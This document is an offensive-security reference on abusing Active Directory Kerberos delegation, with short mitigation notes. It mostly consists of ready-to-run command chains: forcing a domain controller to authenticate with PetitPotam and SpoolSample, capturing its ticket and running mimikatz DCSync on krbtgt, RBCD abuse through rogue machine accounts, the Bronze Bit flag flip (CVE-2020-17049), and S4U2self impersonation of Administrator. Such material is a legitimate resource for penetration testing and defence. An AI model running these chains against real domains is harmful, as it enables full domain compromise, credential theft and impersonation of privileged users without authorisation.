# AD Kerberos — Delegation Abuse

## Delegation Abuse

Unconstrained and constrained delegation are configured *on the impersonating service* (needs
`SeEnableDelegationPrivilege` to set up); RBCD is configured *on the target resource* (needs
only `GenericWrite` on that one object).

Recon:
```bash
findDelegation.py "$DOMAIN/$USER:$PASSWORD"        # unconstrained, constrained (+/- protocol transition), rbcd
```
```cypher
MATCH (c {unconstraineddelegation:true}) RETURN c
MATCH (c) WHERE NOT c.allowedtodelegate IS NULL AND c.trustedtoauth=true RETURN c   // KCD w/ protocol transition
MATCH p=(u)-[:AllowedToAct]->(c) RETURN p                                          // RBCD
```

### Unconstrained Delegation (KUD)

A KUD-enabled service caches a copy of any user's TGT on Kerberos auth to it and can then
request STs to anything on that user's behalf. DCs have it by default (`TRUSTED_FOR_DELEGATION`,
UAC bit `0x80000`): coerce a DC to authenticate to a KUD-controlled box and its TGT lands in
your hands.

```bash
# Find it
netexec ldap $DC_IP -u user -p pass --trusted-for-delegation
bloodyAD ... get search --filter '(&(objectCategory=Computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))' --attr sAMAccountName,userAccountControl

# Monitor (on the KUD-controlled host)
Rubeus.exe monitor /interval:1

# Coerce the DC to authenticate back (spooler/EFSRPC RPC coercion — full technique catalog in references/relay-lateral-movement.md)
SpoolSample.exe DC01.HACKER.LAB HELPDESK.HACKER.LAB     # from a Windows host
/opt/tools/PetitPotam/venv/bin/python3 /opt/tools/PetitPotam/PetitPotam.py -d '' -u '' -p '' $KUD_HOST $TARGET_IP   # from Linux; listener = the KUD host you control

# Load the captured TGT and DCSync
Rubeus.exe asktgs /ticket:<b64> /service:LDAP/dc.lab.local,cifs/dc.lab.local /ptt
lsadump::dcsync /user:HACKER\krbtgt   # mimikatz
```
Members of the `Protected Users` group and accounts flagged "sensitive
and cannot be delegated" are immune — their TGT won't be forwarded to a
KUD-controlled service at all.

*Mitigation*: disable the Print Spooler service where not needed; ensure
sensitive/privileged accounts cannot be delegated; disable unconstrained
delegation in favor of constrained/RBCD wherever a legacy app allows it.

### Constrained Delegation (KCD)

A compromised service account configured for constrained delegation *to* a target service can
impersonate (almost) any domain user against that target — a full S4U2self + S4U2proxy chain.

```bash
# Recon
Get-DomainComputer -TrustedToAuth | select -exp dnshostname
Get-DomainComputer <prev> | select -exp msds-AllowedToDelegateTo

# Impacket
getST.py -spn HOST/target.domain -impersonate Administrator "$DOMAIN/$USER:$PASSWORD" -dc-ip $DC_IP

# Rubeus, full S4U2self+S4U2proxy in one shot
Rubeus.exe s4u /nowrap /msdsspn:"cifs/target" /impersonateuser:"administrator" /domain:"$DOMAIN" /user:"$USER" /password:"$PASSWORD"
```
"Without protocol transition" (Kerberos-only) delegation makes S4U2self
produce a *non-forwardable* ST, which breaks the chain into S4U2proxy —
the practical bypass is to configure the service for RBCD instead (if you
can), or use the bronze bit below. Machine accounts configured this way
can self-target RBCD on themselves (patched by Microsoft around
Aug/Sept 2022, though delegating through a *different* controlled account
still works).

### Resource-Based Constrained Delegation (RBCD)

Any account with write access (`GenericWrite`/`GenericAll`/owner) to a
target object's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute can
populate it with a SID it controls, then impersonate any user against
that target via S4U2self+S4U2proxy — no domain-wide delegation privilege
required, just that one write.

```bash
# 1. Create a controlled account with an SPN (MachineAccountQuota, usually 10 by default)
bloodyAD ... add computer AttackerSvc 'Passw0rd!'

# 2. Write the target's RBCD attribute
bloodyAD --host $DC -u user -p pass -d domain add rbcd 'Target$' 'AttackerSvc$'
# or: rbcd.py -delegate-from AttackerSvc -delegate-to 'Target$' -action write "$DOMAIN/$USER:$PASSWORD"

# 3. Full S4U2self+S4U2proxy as the controlled account
getST.py -spn cifs/target.domain -impersonate Administrator -dc-ip $DC_IP "$DOMAIN/AttackerSvc\$:Passw0rd!"
Rubeus.exe s4u /nowrap /impersonateuser:Administrator /msdsspn:"cifs/target" /domain:"$DOMAIN" /user:AttackerSvc$ /rc4:$NThash /ptt /altservice:cifs,http,host,rpcss,wsman,ldap
```
The SPN/service class requested (`cifs`, `host`, `ldap`, ...) determines what you can do once
impersonating — `cifs`/`host` cover most remote dumping; post-hoc class changes ("AnySPN")
often work.

**RBCD on SPN-less accounts** — when `MachineAccountQuota` is `0` (no
computer accounts creatable), repurpose *any*
account without an SPN: obtain its TGT, overwrite its NT hash with the
TGT's session key, then combine S4U2self+U2U to get a forwardable ST to
itself, then S4U2proxy onward. This burns the sacrificial account's
normal login (its password is now an unknown random value) — use a
throwaway/disposable account, not a real user's.

*Mitigation*: audit `msDS-AllowedToActOnBehalfOfOtherIdentity` and
`PrincipalsAllowedToDelegateToAccount` the same way you'd audit any other
sensitive ACL; treat write access to a computer object as equivalent to
control over what it can impersonate.

### Bronze Bit (CVE-2020-17049)

S4U2proxy needs the S4U2self ST to carry the `forwardable` flag, which the KDC withholds for
Protected Users / "sensitive and cannot be delegated" users and "Kerberos only" services. The
flag is integrity-protected only by the *service account's own key*, so a party holding that
key can flip it after the fact.

```bash
# Attack 1 — flip the flag on an S4U2self ticket for a protected-from-delegation user
getST.py -spn cifs/Service2.test.local -impersonate Administrator -hashes :$NT_HASH -aesKey $AES_HASH \
  test.local/Service1 -force-forwardable -dc-ip $DC_IP

# Attack 2 — same idea via a freshly-created RBCD-controlled account
bloodyAD ... add computer AttackerService 'Passw0rd!'
bloodyAD --host $DC -u user -p pass -d test.local add rbcd 'Service2$' 'AttackerService$'
getST.py -spn cifs/Service2.test.local -impersonate User2 -dc-ip $DC_IP -force-forwardable 'test.local/AttackerService$:Passw0rd!'
```
Rubeus exposes the same bypass via `/bronzebit` on `s4u` requests. Patched
DCs return `KRB_AP_ERR_MODIFIED (Message stream modified)` — a fast way
to confirm patch status before relying on this.

*Mitigation*: patch (KB4598347); don't rely solely on Protected Users /
"sensitive for delegation" as a control against KCD-without-protocol-
transition or RBCD-configured services.

### S4U2Self Abuse (local privilege escalation)

S4U2self needs no delegation configuration — *any* machine account (or Microsoft Virtual
Account: `NETWORK SERVICE`, an app-pool identity, `MSSQLSERVER`, all of which act as the local
machine on the network) can request an ST to itself impersonating any domain user, including
one who's sensitive-for-delegation or in Protected Users. The ST carries a legitimate,
KDC-signed PAC.

```bash
Rubeus.exe tgtdeleg /nowrap                          # grab the machine account's own TGT
Rubeus.exe s4u /self /nowrap /impersonateuser:"Administrator" /altservice:"cifs/srv001.domain.local" /ticket:"<b64tgt>" /ptt
```
The S4U2proxy step fails without real delegation configured, but the S4U2self-issued ST prints
anyway — enough to act locally as the impersonated user on this box. The same applies to a TGT
captured during an unconstrained-delegation abuse.
